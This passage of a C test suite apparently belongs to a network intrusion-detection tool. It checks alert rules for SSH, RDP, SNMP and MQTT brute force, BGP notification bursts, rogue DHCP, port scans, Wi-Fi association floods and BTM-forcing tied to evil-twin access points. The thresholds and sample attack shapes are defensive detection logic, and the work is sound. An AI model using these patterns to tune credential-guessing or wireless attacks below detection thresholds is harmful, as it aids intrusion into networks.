    seed_bgp_session(&s, "10.0.0.1", "10.0.0.2", 3);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_BGP_NOTIFICATION_BURST);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT_STR(s.alerts[idx].match_ip, "10.0.0.1");
    ASSERT_EQ((int)s.alerts[idx].match_port, 179);
    ASSERT(strstr(s.alerts[idx].detail, "3 BGP NOTIFICATION") != NULL);
}

static void test_bgp_notification_burst_below_threshold_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_bgp_session(&s, "10.0.0.1", "10.0.0.2", 2);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_BGP_NOTIFICATION_BURST), -1);
}

static void test_bgp_notification_burst_per_peer_pair(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_bgp_session(&s, "10.0.0.1", "10.0.0.2", 5);
    seed_bgp_session(&s, "10.0.0.3", "10.0.0.4", 4);
    alerts_update(&s);
    int count = 0;
    for (int k = 0; k < s.alert_count; k++) {
        if (s.alerts[k].type == ALERT_TYPE_BGP_NOTIFICATION_BURST) count++;
    }
    ASSERT_EQ(count, 2);
}

/* ── SSH brute force ────────────────────────────────────── */

/* #202: rule_ssh_brute_force() reads e->brute_count — banners inside
 * the sliding ssh.brute_window_s window, kept current by
 * ssh_snoop_snapshot() from a private ring (src/ssh_snoop.c) — not
 * the lifetime banner_count. The real windowing arithmetic (a spread
 * sweep staying low, a burst crossing threshold, an idle flow decaying
 * back down) is exercised against that ring directly in
 * tests/test_ssh_snoop.c; here brute_count is seeded alongside
 * banner_count so these threshold-mapping tests keep exercising the
 * same shape they always did. */
static void seed_ssh_flow(sloth_state_t *s, const char *src_ip,
                           const char *dst_ip, int banner_count) {
    if (s->ssh_flow_count >= MAX_SSH_FLOWS) return;
    ssh_flow_t *e = &s->ssh_flows[s->ssh_flow_count++];
    memset(e, 0, sizeof(*e));
    snprintf(e->src_ip, sizeof(e->src_ip), "%s", src_ip);
    snprintf(e->dst_ip, sizeof(e->dst_ip), "%s", dst_ip);
    snprintf(e->server_banner, sizeof(e->server_banner),
             "SSH-2.0-OpenSSH_8.9");
    e->banner_count = banner_count;
    e->brute_count  = banner_count;
    e->last_seen    = time(NULL);
}

/* Once the window has decayed (ssh_snoop_snapshot() would report a
 * lower brute_count on the next tick, per test_ssh_snoop.c), the rule
 * must stop re-asserting the incident — `evaluations` (bumped once
 * per fire() call, #98) must not move on a tick where brute_count is
 * back under threshold. Pre-#202 the rule read the lifetime
 * banner_count, which cannot fall while the row exists, so it fired
 * on literally every tick forever (one reference host: 131,014 fires
 * on 10 real logins). */
static void test_ssh_brute_force_idle_flow_stops(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_ssh_flow(&s, "10.0.0.5", "10.0.0.10", 10);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_SSH_BRUTE_FORCE);
    ASSERT(idx >= 0);
    if (idx < 0) return;
    uint32_t evals_before = s.alerts[idx].evaluations;

    /* No new banners landed; the flow's window has aged out. */
    s.ssh_flows[0].brute_count = 0;
    alerts_update(&s);
    idx = find_alert(&s, ALERT_TYPE_SSH_BRUTE_FORCE);
    ASSERT(idx >= 0);
    if (idx >= 0)
        ASSERT_EQ((int)s.alerts[idx].evaluations, (int)evals_before);
}

static void test_ssh_brute_force_fires_at_threshold(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_ssh_flow(&s, "10.0.0.5", "10.0.0.10", 10);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_SSH_BRUTE_FORCE);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT_STR(s.alerts[idx].match_ip, "10.0.0.5");
    ASSERT_EQ((int)s.alerts[idx].match_port, 22);
    ASSERT(strstr(s.alerts[idx].detail, "10 SSH banners") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "OpenSSH") != NULL);
}

static void test_ssh_brute_force_below_threshold_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_ssh_flow(&s, "10.0.0.5", "10.0.0.10", 9);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_SSH_BRUTE_FORCE), -1);
}

static void test_ssh_brute_force_per_pair(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_ssh_flow(&s, "10.0.0.5", "10.0.0.10", 25);
    seed_ssh_flow(&s, "10.0.0.6", "10.0.0.11", 15);
    alerts_update(&s);
    int count = 0;
    for (int k = 0; k < s.alert_count; k++) {
        if (s.alerts[k].type == ALERT_TYPE_SSH_BRUTE_FORCE) count++;
    }
    ASSERT_EQ(count, 2);
}

/* ── RDP brute force ────────────────────────────────────── */

/* #202: same fix as SSH above — e->brute_count mirrors
 * connect_req_count here for the same reason. */
static void seed_rdp_flow(sloth_state_t *s, const char *src_ip,
                           const char *dst_ip, int cr_count,
                           const char *cookie) {
    if (s->rdp_flow_count >= MAX_RDP_FLOWS) return;
    rdp_flow_t *e = &s->rdp_flows[s->rdp_flow_count++];
    memset(e, 0, sizeof(*e));
    snprintf(e->src_ip, sizeof(e->src_ip), "%s", src_ip);
    snprintf(e->dst_ip, sizeof(e->dst_ip), "%s", dst_ip);
    if (cookie) snprintf(e->last_cookie, sizeof(e->last_cookie),
                          "%s", cookie);
    e->connect_req_count = cr_count;
    e->brute_count       = cr_count;
    e->last_seen         = time(NULL);
}

/* Same shape as SSH's sibling test above. */
static void test_rdp_brute_force_idle_flow_stops(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_rdp_flow(&s, "203.0.113.7", "10.0.0.20", 10, "administrator");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_RDP_BRUTE_FORCE);
    ASSERT(idx >= 0);
    if (idx < 0) return;
    uint32_t evals_before = s.alerts[idx].evaluations;

    s.rdp_flows[0].brute_count = 0;
    alerts_update(&s);
    idx = find_alert(&s, ALERT_TYPE_RDP_BRUTE_FORCE);
    ASSERT(idx >= 0);
    if (idx >= 0)
        ASSERT_EQ((int)s.alerts[idx].evaluations, (int)evals_before);
}

static void test_rdp_brute_force_fires_at_threshold(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_rdp_flow(&s, "203.0.113.7", "10.0.0.20", 10, "administrator");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_RDP_BRUTE_FORCE);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT_STR(s.alerts[idx].match_ip, "203.0.113.7");
    ASSERT_EQ((int)s.alerts[idx].match_port, 3389);
    ASSERT(strstr(s.alerts[idx].detail, "10 RDP CRs") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "administrator") != NULL);
}

static void test_rdp_brute_force_below_threshold_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_rdp_flow(&s, "203.0.113.7", "10.0.0.20", 9, "admin");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_RDP_BRUTE_FORCE), -1);
}

static void test_rdp_brute_force_per_pair(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_rdp_flow(&s, "203.0.113.7", "10.0.0.20", 25, "alice");
    seed_rdp_flow(&s, "203.0.113.8", "10.0.0.21", 15, "bob");
    alerts_update(&s);
    int count = 0;
    for (int k = 0; k < s.alert_count; k++) {
        if (s.alerts[k].type == ALERT_TYPE_RDP_BRUTE_FORCE) count++;
    }
    ASSERT_EQ(count, 2);
}

/* No mstshash cookie observed — detail still renders without crashing. */
static void test_rdp_brute_force_no_cookie(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_rdp_flow(&s, "203.0.113.7", "10.0.0.20", 11, NULL);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_RDP_BRUTE_FORCE);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "user=?") != NULL);
}

/* ── SNMP community brute force ─────────────────────────── */

/* #203: same fix as SSH/RDP (#202) — rule_snmp_community_brute()
 * reads e->brute_count, new communities inside the sliding
 * snmp.brute_window_s window (kept by snmp_snoop_snapshot(), exercised
 * against the real ring in tests/test_snmp_snoop.c), not the lifetime
 * community_count. Seeded alongside it here so these threshold tests
 * keep their shape. */
static void seed_snmp_flow(sloth_state_t *s, const char *src_ip,
                            const char *dst_ip, int community_count,
                            const char *last_comm) {
    if (s->snmp_flow_count >= MAX_SNMP_FLOWS) return;
    snmp_flow_t *e = &s->snmp_flows[s->snmp_flow_count++];
    memset(e, 0, sizeof(*e));
    snprintf(e->src_ip, sizeof(e->src_ip), "%s", src_ip);
    snprintf(e->dst_ip, sizeof(e->dst_ip), "%s", dst_ip);
    e->community_count = community_count;
    e->brute_count     = community_count;
    if (last_comm) snprintf(e->last_community, sizeof(e->last_community),
                             "%s", last_comm);
    e->last_seen = time(NULL);
}

/* Once the window has decayed, the rule must stop re-asserting the
 * incident: `evaluations` holds flat on a tick where brute_count is
 * back under threshold while the lifetime community_count still reads
 * 5. Seen red with the rule reverted to `e->community_count <
 * SNMP_COMMUNITY_BRUTE_THRESHOLD` (evaluations 1 -> 2). */
static void test_snmp_community_brute_idle_flow_stops(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_snmp_flow(&s, "10.0.0.5", "10.0.0.10", 5, "private");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_SNMP_COMMUNITY_BRUTE);
    ASSERT(idx >= 0);
    if (idx < 0) return;
    uint32_t evals_before = s.alerts[idx].evaluations;

    s.snmp_flows[0].brute_count = 0;   /* window aged out */
    alerts_update(&s);
    idx = find_alert(&s, ALERT_TYPE_SNMP_COMMUNITY_BRUTE);
    ASSERT(idx >= 0);
    if (idx >= 0)
        ASSERT_EQ((int)s.alerts[idx].evaluations, (int)evals_before);
}

static void test_snmp_community_brute_fires_at_threshold(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_snmp_flow(&s, "10.0.0.5", "10.0.0.10", 5, "private");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_SNMP_COMMUNITY_BRUTE);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT_STR(s.alerts[idx].match_ip, "10.0.0.5");
    ASSERT_EQ((int)s.alerts[idx].match_port, 161);
    ASSERT(strstr(s.alerts[idx].detail, "5 SNMP communities") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "private") != NULL);
}

static void test_snmp_community_brute_below_threshold_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_snmp_flow(&s, "10.0.0.5", "10.0.0.10", 4, "public");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_SNMP_COMMUNITY_BRUTE), -1);
}

static void test_snmp_community_brute_per_pair(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_snmp_flow(&s, "10.0.0.5", "10.0.0.10", 8, "cisco");
    seed_snmp_flow(&s, "10.0.0.6", "10.0.0.11", 6, "admin");
    alerts_update(&s);
    int count = 0;
    for (int k = 0; k < s.alert_count; k++) {
        if (s.alerts[k].type == ALERT_TYPE_SNMP_COMMUNITY_BRUTE) count++;
    }
    ASSERT_EQ(count, 2);
}

/* ── MQTT broker brute force ────────────────────────────── */

/* #203: the rule reads brute_connects / brute_fails, each from its own
 * window in mqtt_snoop.c (tests/test_mqtt_snoop.c drives the rings),
 * not the lifetime connect_count / connack_fail_count. Seeded alongside
 * them here so the threshold tests keep their shape. */
static void seed_mqtt_flow(sloth_state_t *s, const char *src_ip,
                            const char *dst_ip, int connect_count,
                            int fail_count, const char *user) {
    if (s->mqtt_flow_count >= MAX_MQTT_FLOWS) return;
    mqtt_flow_t *e = &s->mqtt_flows[s->mqtt_flow_count++];
    memset(e, 0, sizeof(*e));
    snprintf(e->src_ip, sizeof(e->src_ip), "%s", src_ip);
    snprintf(e->dst_ip, sizeof(e->dst_ip), "%s", dst_ip);
    e->connect_count      = connect_count;
    e->connack_fail_count = fail_count;
    e->brute_connects     = connect_count;
    e->brute_fails        = fail_count;
    e->proto_level        = 4;
    if (user) snprintf(e->last_username, sizeof(e->last_username),
                        "%s", user);
    e->last_seen = time(NULL);
}

/* Fire on one path, age that path's window out, and the rule must not
 * re-assert the incident (`evaluations` flat). One test per path, so
 * each half of the trip condition is pinned on its own: seen red with
 * `e->connect_count >= MQTT_BROKER_BRUTE_CONNECTS` restored (connect
 * test, evaluations 1 -> 2) and, separately, with
 * `e->connack_fail_count >= MQTT_BROKER_BRUTE_FAILS` restored (fail
 * test, same). */
static void mqtt_idle_path_stops(int connects, int fails) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_mqtt_flow(&s, "10.0.0.5", "10.0.0.10", connects, fails, "admin");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_MQTT_BROKER_BRUTE);
    ASSERT(idx >= 0);
    if (idx < 0) return;
    uint32_t evals_before = s.alerts[idx].evaluations;

    s.mqtt_flows[0].brute_connects = 0;   /* windows aged out */
    s.mqtt_flows[0].brute_fails    = 0;
    alerts_update(&s);
    idx = find_alert(&s, ALERT_TYPE_MQTT_BROKER_BRUTE);
    ASSERT(idx >= 0);
    if (idx >= 0)
        ASSERT_EQ((int)s.alerts[idx].evaluations, (int)evals_before);
}
static void test_mqtt_brute_idle_connects_stop(void) { mqtt_idle_path_stops(10, 0); }
static void test_mqtt_brute_idle_fails_stop(void)    { mqtt_idle_path_stops(0, 5); }

static void test_mqtt_brute_fires_at_connect_threshold(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_mqtt_flow(&s, "10.0.0.5", "10.0.0.10", 10, 0, "admin");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_MQTT_BROKER_BRUTE);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT_EQ((int)s.alerts[idx].match_port, 1883);
    ASSERT(strstr(s.alerts[idx].detail, "10 CONNECTs") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "admin") != NULL);
}

static void test_mqtt_brute_fires_at_fail_threshold(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_mqtt_flow(&s, "10.0.0.5", "10.0.0.10", 5, 5, "iot-user");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_MQTT_BROKER_BRUTE);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "5 fails") != NULL);
}

static void test_mqtt_brute_below_both_thresholds_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_mqtt_flow(&s, "10.0.0.5", "10.0.0.10", 9, 4, "user");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_MQTT_BROKER_BRUTE), -1);
}

static void test_mqtt_brute_per_pair(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_mqtt_flow(&s, "10.0.0.5", "10.0.0.10", 25, 0, "a");
    seed_mqtt_flow(&s, "10.0.0.6", "10.0.0.11", 12, 0, "b");
    alerts_update(&s);
    int count = 0;
    for (int k = 0; k < s.alert_count; k++) {
        if (s.alerts[k].type == ALERT_TYPE_MQTT_BROKER_BRUTE) count++;
    }
    ASSERT_EQ(count, 2);
}

/* Kills the dup-detection mutations on line 635 (`dup = 1` → 2/0) and
 * the dup-strcmp comparison: the same server seen many times must
 * count as one server, not many. */
static void test_rogue_dhcp_dedup_same_server(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    for (int i = 0; i < 5; i++)
        add_dhcp_event(&s, "aa:bb:cc:dd:ee:01", "192.168.1.1", 5);
    alerts_update(&s);
    /* Five observations, one server — no rogue. */
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_ROGUE_DHCP), -1);
}

/* ── Dedup ───────────────────────────────────────────────── */

static void test_dedup_increments_count(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_scan(&s, "10.0.0.99", 15, 1);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_PORT_SCAN);
    ASSERT(idx >= 0);
    int first_count = s.alerts[idx].count;
    ASSERT_EQ(first_count, 1);

    /* same state, fire again */
    alerts_update(&s);
    idx = find_alert(&s, ALERT_TYPE_PORT_SCAN);
    ASSERT(idx >= 0);
    ASSERT_EQ(s.alerts[idx].count, 2);
    /* only one entry (no duplicates) */
    int ps_entries = 0;
    for (int i = 0; i < s.alert_count; i++)
        if (s.alerts[i].type == ALERT_TYPE_PORT_SCAN) ps_entries++;
    ASSERT_EQ(ps_entries, 1);
}

static void test_distinct_keys_create_distinct_alerts(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_scan(&s, "10.0.0.99", 15, 1);
    add_scan(&s, "10.0.0.55", 12, 1);
    alerts_update(&s);
    int n = 0;
    for (int i = 0; i < s.alert_count; i++)
        if (s.alerts[i].type == ALERT_TYPE_PORT_SCAN) n++;
    ASSERT_EQ(n, 2);
}

/* ── Snapshot ordering ────────────────────────────────────── */

static void test_snapshot_newest_first(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);

    /* First fire an old alert by stuffing the engine via two updates with
       different state. With current API we can't predate first_seen, but
       newer alerts will have a later last_seen. */
    add_scan(&s, "10.0.0.10", 15, 1);
    alerts_update(&s);

    /* sleep cheating: just call update again with a different IP — both will
       have last_seen ~= now, but in the order alerts were created. */
    seed_state(&s);
    add_scan(&s, "10.0.0.20", 20, 1);
    alerts_update(&s);

    /* the most recently fired key should now be at index 0 (newest first) */
    ASSERT(s.alert_count >= 2);
    /* whichever ordering: both have type PORT_SCAN, last_seen >= the other.
       Confirm sorted descending. */
    for (int i = 1; i < s.alert_count; i++)
        ASSERT(s.alerts[i - 1].last_seen >= s.alerts[i].last_seen);
}

/* ── View / key ──────────────────────────────────────────── */

static void test_view_draw_empty(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    view_alerts_draw(&s);
    ASSERT_LINE_HAS(0, "Alerts: 0 total");
    ASSERT_SCREEN_HAS("(no alerts -- everything looks normal)");
}

static void test_view_draw_populated(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_scan(&s, "10.0.0.99", 15, 1);
    add_dns_query(&s, "192.168.1.5", "malware.testing.com");
    add_conn(&s, "192.0.2.66", 443);
    alerts_update(&s);
    ASSERT_GE(s.alert_count, 3);
    view_alerts_draw(&s);
}

/* The detail panel formats first_seen and last_seen in one statement.
 * With localtime() both pointers alias the same static struct tm, so the
 * second call overwrote the first and "First seen" printed the last-seen
 * time — found by cppcheck (localtimeCalled, #95). Timestamps are days
 * apart so no timezone can make the two strings coincide. */
static void test_view_detail_first_seen_is_not_last_seen(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    alert_t *a = &s.alerts[0];
    a->sev = ALERT_SEV_WARN;
    snprintf(a->title, sizeof(a->title), "detail-time");
    a->first_seen = (time_t)1700000000;
    a->last_seen  = a->first_seen + 3 * 86400 + 3723;
    a->count = 2;
    s.alert_count  = 1;
    s.alert_sel    = 0;
    s.alert_detail = 1;

    char want1[32], want2[32];
    struct tm tm;
    ASSERT(localtime_r(&a->first_seen, &tm) != NULL);
    strftime(want1, sizeof(want1), "%Y-%m-%d %H:%M:%S", &tm);
    ASSERT(localtime_r(&a->last_seen, &tm) != NULL);
    strftime(want2, sizeof(want2), "%Y-%m-%d %H:%M:%S", &tm);
    ASSERT(strcmp(want1, want2) != 0);

    char line1[64], line2[64];
    snprintf(line1, sizeof(line1), "First seen: %s", want1);
    snprintf(line2, sizeof(line2), "Last seen:  %s", want2);

    static char buf[16384];
    /* Rendered through ncurses into the offscreen screen (#116), and
     * read back from the cells rather than from a redirected stdout. */
    tui_test_erase();
    view_alerts_draw(&s);
    tui_test_screen(buf, sizeof(buf));

    ASSERT(strstr(buf, line1) != NULL);
    ASSERT(strstr(buf, line2) != NULL);
}

/* first_seen is the finding's and survives every reopen (#170), so a
 * span measured from it covers the quiet gaps between incidents. The
 * detail pane times "sustained" from this incident's start
 * (first_detected) and shows the finding's start and its reopens
 * apart. Seen red with span_s back on a->first_seen ("sustained over
 * 176400s"). */
static void test_view_detail_times_the_incident_not_the_finding(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    alert_t *a = &s.alerts[0];
    a->sev = ALERT_SEV_WARN;
    snprintf(a->title, sizeof(a->title), "reopened");
    a->first_seen     = (time_t)1700000000;
    a->first_detected = a->first_seen + 2 * 86400;
    a->last_seen      = a->first_detected + 3600;
    a->reopen_count   = 2;
    a->count = 3;
    s.alert_count  = 1;
    s.alert_sel    = 0;
    s.alert_detail = 1;

    char want[32], line[64];
    struct tm tm;
    ASSERT(localtime_r(&a->first_detected, &tm) != NULL);
    strftime(want, sizeof(want), "%Y-%m-%d %H:%M:%S", &tm);
    snprintf(line, sizeof(line), "Incident:   %s", want);

    static char buf[16384];
    tui_test_erase();
    view_alerts_draw(&s);
    tui_test_screen(buf, sizeof(buf));
    ASSERT(strstr(buf, line) != NULL);
    ASSERT(strstr(buf, "(reopened 2 times)") != NULL);
    ASSERT(strstr(buf, "(sustained over 3600s)") != NULL);
}

static void test_view_key_nav(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_scan(&s, "10.0.0.99", 15, 1);
    add_scan(&s, "10.0.0.55", 12, 1);
    alerts_update(&s);
    ASSERT_EQ(s.alert_sel, 0);
    view_alerts_key(&s, SLOTH_KEY_DOWN);
    ASSERT_EQ(s.alert_sel, 1);
    view_alerts_key(&s, SLOTH_KEY_UP);
    ASSERT_EQ(s.alert_sel, 0);
}

static void test_view_key_clear(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_scan(&s, "10.0.0.99", 15, 1);
    alerts_update(&s);
    ASSERT_GT(s.alert_count, 0);
    view_alerts_key(&s, 'c');
    ASSERT_EQ(s.alert_count, 0);

    /* underlying engine cleared too — a second update with no triggers
       should leave the count at zero. */
    seed_state(&s);
    alerts_update(&s);
    ASSERT_EQ(s.alert_count, 0);
}


/* ── Assoc-request flood (#60) ───────────────────────────── */

static void feed_assoc_reqs(const uint8_t bssid[6], int n, int stas) {
    for (int i = 0; i < n; i++) {
        assoc_req_t r;
        memset(&r, 0, sizeof(r));
        memcpy(r.bssid, bssid, 6);
        r.sta[0] = 0x12; r.sta[1] = 0x22; r.sta[2] = 0x33;
        r.sta[3] = 0x44; r.sta[4] = 0x55; r.sta[5] = (uint8_t)(i % stas);
        assoc_request_observe(&r, -50, 6);
    }
}

static void test_assoc_flood_fires(void) {
    alerts_clear();
    assoc_flood_clear();
    assoc_request_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t ap[6] = { 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x11 };
    feed_assoc_reqs(ap, ASSOC_FLOOD_THRESH + 5, 8);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_ASSOC_FLOOD);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT(strstr(s.alerts[idx].detail, "aa:bb:cc:dd:ee:11") != NULL);
    /* Many sources at high rate is the spoofed-MAC shape. */
    ASSERT(strstr(s.alerts[idx].detail, "spoofed-MAC flood") != NULL);
    assoc_flood_clear(); assoc_request_clear();
}

static void test_assoc_flood_quiet_no_fire(void) {
    alerts_clear();
    assoc_flood_clear();
    assoc_request_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t ap[6] = { 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x12 };
    feed_assoc_reqs(ap, 5, 3);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_ASSOC_FLOOD), -1);
    assoc_flood_clear(); assoc_request_clear();
}

static void test_assoc_flood_few_sources_labelled(void) {
    /* Same rate, one source: a targeted or broken client, not a
     * spoofing flood. The detail has to say which, since the response
     * differs. */
    alerts_clear();
    assoc_flood_clear();
    assoc_request_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t ap[6] = { 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x13 };
    feed_assoc_reqs(ap, ASSOC_FLOOD_THRESH + 2, 1);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_ASSOC_FLOOD);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "from 1 STA ") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "few sources") != NULL);
    assoc_flood_clear(); assoc_request_clear();
}

static void test_assoc_flood_my_network_is_crit(void) {
    alerts_clear();
    assoc_flood_clear();
    assoc_request_clear();
    ownership_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t ap[6] = { 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x14 };
    ownership_add_bssid("aa:bb:cc:dd:ee:14");
    feed_assoc_reqs(ap, ASSOC_FLOOD_THRESH + 1, 6);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_ASSOC_FLOOD);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT(strstr(s.alerts[idx].detail, "YOUR network") != NULL);
    ownership_clear();
    assoc_flood_clear(); assoc_request_clear();
}


/* ── BTM forcing (#59) ───────────────────────────────────── */

static const uint8_t BTM_AP[6]   = { 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x20 };
static const uint8_t BTM_STA[6]  = { 0x12, 0x34, 0x56, 0x78, 0x9a, 0xbc };
static const uint8_t BTM_CAND[6] = { 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x21 };

/* Drive the steering table directly. The frame-level path is covered in
 * test_action_snoop.c; here the question is what the rule does with a
 * populated table, so the parser is not in the loop. */
static void feed_btm_reqs(const uint8_t bssid[6], const uint8_t sta[6],
                          int n, int imminent, const uint8_t *cand) {
    time_t now = time(NULL);
    for (int i = 0; i < n; i++) {
        sloth_btm_req_t r;
        memset(&r, 0, sizeof(r));
        memcpy(r.bssid, bssid, 6);
        memcpy(r.target_sta, sta, 6);
        r.request_mode = imminent ? BTM_REQ_DISASSOC_IMM
                                  : BTM_REQ_PREF_CANDIDATE;
        r.disassoc_timer = 10;
        if (cand) {
            memcpy(r.candidate_bssids[0], cand, 6);
            r.candidate_count = 1;
        }
        btm_observe(&r, now);
    }
}

/* Put a BSSID in the beacon snapshot so the "never beaconed" tells can
 * be exercised in both directions. */
static void add_beacon_ap(sloth_state_t *s, const uint8_t bssid[6],
                          const char *ssid) {
    beacon_ap_t *a = &s->beacon_aps[s->beacon_count++];
    memset(a, 0, sizeof(*a));
    memcpy(a->bssid, bssid, 6);
    snprintf(a->ssid, sizeof(a->ssid), "%s", ssid);
    snprintf(a->enc,  sizeof(a->enc),  "WPA2");
    a->last_seen = time(NULL);
}

static void test_btm_abuse_fires_at_threshold(void) {
    alerts_clear(); btm_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    add_beacon_ap(&s, BTM_AP, "corp-wifi");
    feed_btm_reqs(BTM_AP, BTM_STA, BTM_ABUSE_THRESH, 1, NULL);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_BTM_ABUSE);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT(strstr(s.alerts[idx].detail, "aa:bb:cc:dd:ee:20") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "12:34:56:78:9a:bc") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "evil-twin=no") != NULL);
    ASSERT_EQ(strcmp(s.alerts[idx].technique, "T1498"), 0);
    btm_clear();
}

static void test_btm_abuse_below_threshold_quiet(void) {
    alerts_clear(); btm_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    add_beacon_ap(&s, BTM_AP, "corp-wifi");
    feed_btm_reqs(BTM_AP, BTM_STA, BTM_ABUSE_THRESH - 1, 1, NULL);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_BTM_ABUSE), -1);
    btm_clear();
}

static void test_btm_abuse_ignores_ordinary_steering(void) {
    /* Well above the rate, but every Request leaves the client the
     * choice. This is 802.11v load balancing and must stay silent — the
     * assertion that keeps the rule off a busy enterprise AP. */
    alerts_clear(); btm_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    add_beacon_ap(&s, BTM_AP, "corp-wifi");
    feed_btm_reqs(BTM_AP, BTM_STA, BTM_ABUSE_THRESH * 4, 0, NULL);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_BTM_ABUSE), -1);
    btm_clear();
}

static void test_btm_abuse_evil_twin_candidate_is_crit(void) {
    /* The forcing has an identified landing site: the candidate the AP
     * is pointing the client at is the rogue half of a detected twin
     * pair. That is the difference between a DoS and a completed AiTM
     * setup, so it is the escalation. */
    alerts_clear(); btm_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    add_beacon_ap(&s, BTM_AP,   "corp-wifi");
    add_beacon_ap(&s, BTM_CAND, "corp-wifi");
    twin_episode_t *t = &s.twin_episodes[s.twin_episode_count++];
    memset(t, 0, sizeof(*t));
    snprintf(t->ssid, sizeof(t->ssid), "corp-wifi");
    memcpy(t->real_bssid, BTM_AP,   6);
